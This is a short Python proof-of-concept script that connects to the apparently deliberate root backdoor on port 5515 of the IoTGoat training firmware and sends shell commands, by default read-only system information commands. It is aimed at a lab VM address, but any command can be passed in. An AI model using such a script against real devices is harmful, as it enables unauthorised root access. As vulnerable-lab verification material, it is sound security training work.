import argparse
import socket
import time


def main():
    parser = argparse.ArgumentParser(
        description='Non-destructive PoC verification for IoTGoat TCP root backdoor.'
    )
    parser.add_argument('--target', default='192.168.116.129', help='Target VM IP (default: 192.168.116.129)')
    parser.add_argument('--port', type=int, default=5515, help='Target TCP port (default: 5515)')
    parser.add_argument('--cmd', default='id; uname -a; cat /etc/openwrt_release', help='Read-only command to execute')
    args = parser.parse_args()

    print(f"[*] Connecting to {args.target}:{args.port} ...")
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.settimeout(5)
        s.connect((args.target, args.port))

        banner = s.recv(1024)
        print(f"[+] Banner received:\n{banner.decode(errors='ignore')}")

        cmd_bytes = (args.cmd + '\n').encode('utf-8')
        print(f"[*] Sending command: {args.cmd}")
        s.sendall(cmd_bytes)

        time.sleep(1)
        response = s.recv(4096)
        print(f"[+] Command output:\n{response.decode(errors='ignore')}")

    print("[+] Test completed successfully!")


if __name__ == '__main__':
    main()
